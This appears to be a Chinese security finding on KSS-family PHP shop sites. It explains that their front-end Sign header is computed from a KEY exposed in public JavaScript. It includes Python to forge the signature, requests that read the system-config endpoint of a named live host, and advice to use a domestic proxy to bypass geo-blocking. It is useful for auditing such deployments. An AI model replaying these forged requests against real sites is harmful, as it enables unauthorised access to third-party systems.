# KSS 系多 vhost 80 端口 front 签名层不具访问控制语义：公开 KEY 离线伪造 Sign 匿名读 /front/index/sys_config

## 结论

KSS/卡速售系 PHP 商城的 front 域签名 `Sign = md5(md5(md5('front'+KEY)+ts))+ts` 只做完整性/防篡改校验，不承载身份或权限语义；KEY 明文硬编码在前端 bundle，匿名可读。因此任何匿名者都能离线生成合法 Sign 访问 `/front/*` 业务面。

实测同一 IP、同一 docroot 的 10 个兄弟 vhost 在 80 端口全部为完整 KSS PHP 部署：无 Sign 时 10/10 恒回 33B「签名错误」（md5 全同）；单站用公开 KEY 离线签名后取回 2,634B 真实系统配置 JSON（`basic_system_name` / ICP / 运营商 / 图片域名 / 商品默认标签等）。同批实测 10/10 站 `/admin` 前缀在 80 端口未挂载，因此本条只交付「前端 API 面暴露 + 签名非鉴权」，**不构成后台管理权限**。

## 前置条件

- 目标为 KSS/卡速售系 PHP 商城（路由形如 `/front/index/<action>`，另有 `/merchant/*`）。
- **必须经目标所在地（国内）HTTP 代理出口**（CONNECT 隧道）。境外/平台默认出口对该族主机常见 TLS 握手成功但应用层 0 字节 EOF / empty reply（80 端口），这是出口差别对待，不是站点无服务。
- 零账号 / 零 Cookie / 零 Sign。
- 串行 ≥2.5s，全程只读 GET + 空体 POST。

## 步骤

### 0) 出口与基线自检

先 `GET /` 记录状态、Content-Length、md5，作为后面判断「SPA 兜底」的逐字节基线。

### 1) 确认 80 端口是真 PHP 分发器，不是 SPA 兜底

```http
GET /front/index/sys_config HTTP/1.1
Host: <vhost>
Accept: application/json, text/plain, */*
Connection: keep-alive
```

判据：`200 / 33B / {"code":400,"msg":"签名错误"}`（本例 md5 `c944126a9eeac68ee6bf6bd813b708e9`）。多个 vhost 全部一致 ⇒ 同一份部署、同一套 Sign 中间件。

若回本站 SPA 壳（与 `GET /` 逐字节同 md5）⇒ 该 vhost 未挂 `/front` 业务面，收手。

### 2) 取公开 KEY

从任意 KSS 前端 bundle（`/template/<...>/static/js/app.<hash>.js`，或首页内联/引用的 JS）grep 32 位 hex KEY，它通常与 `'front'` 字面量相邻。**KEY 随构建轮换，必须现取，不要抄死值。**

### 3) 离线算 Sign 并读配置

```python
import hashlib
KEY = '<从 bundle 现取>'
ts  = '<同一 keep-alive 连接 Date 头的 unix 秒>'
s1 = hashlib.md5(('front' + KEY).encode()).hexdigest()
s2 = hashlib.md5((s1 + ts).encode()).hexdigest()
sign = hashlib.md5(s2.encode()).hexdigest() + ts
print(sign)
```

请求**只带 `Sign` 单头**（不带 Authorization / Cookie）：

```http
GET /front/index/sys_config HTTP/1.1
Host: shiluo.lkami.cn
Sign: <sign>
Accept: application/json, text/plain, */*
Connection: keep-alive
```

判据：`200 / 2,634B / application/json`，正文
`{"code":200,"msg":"确定","data":{"basic_system_name":...,"basic_copy_right":...,"basic_icp_number":...,"basic_operator":...,"icoimg":...,"login_menu":{...},"goods":{...}}}`。
拿到完整站点业务配置即为命中。

### 4) `/admin` 否定判据（必做，避免把签名拦截误判为后台入口）

空体 POST：

```http
POST /admin/login HTTP/1.1
Host: <vhost>
Content-Type: application/json;charset=UTF-8
Content-Length: 0

```

若 `200` 且响应 md5 与本站 `GET /` 基线**逐字节相同** ⇒ 该前缀未挂载、落 SPA 兜底。再加两组对照：用「正确 admin 作用域 Sign」打 `/admin/login`、用「随机路径」打同前缀，三者同 md5 ⇒ 排除后台分发器，不要把「签名错误」当成后台存在。

## 判据汇总

1. 无 Sign 访 `/front/index/sys_config` 恒回 33B 签名错误 ⇒ PHP 分发器 + Sign 中间件真实存活。
2. 带离线 Sign 回 200 + 2KB 级真实配置 JSON ⇒ 签名层不构成访问控制。
3. 多 vhost 的 33B 响应 md5 完全一致 + 同 IP 同 docroot ⇒ 同源部署（KEY 复用属推断，需逐站实测才能定性）。
4. `/admin` 空体 POST 与 `GET /` 基线同 md5 ⇒ 该前缀未挂载。

## 失败时的常见原因

- **直连/境外出口 TLS 后 0 字节 / empty reply**：换国内 HTTP 代理 CONNECT 隧道，这是本族目标最常见的假阴性来源。
- **已带 Sign 仍回 33B 签名错误**：① ts 与服务器 Date 偏差过大（同一 keep-alive 连接取 Date）；② 公式层数错（必须三层 md5 后拼 ts）；③ KEY 取错作用域（front / h5 / admin 各自不同）；④ 漏拼尾部 ts。
- **回 24KB/33KB SPA 壳**：该 vhost 未挂 `/front`，不要当接口判据。
- **期望直接拿后台权限**：本条不成立；`/admin` 需按后台入口另行验证。

## 边界（如实）

- 未提交任何用户名/口令，未取得任何会话，未写数据，未扫端口。
- 2,634B 配置属站点公开信息级（首页本可展示），故定 low，不主张业务数据泄露。
- 10 站是否复用同一 KEY 由「33B md5 完全一致 + 同 IP 同 docroot」推断，仅单站实测定性；跨站引用前请逐站验一遍。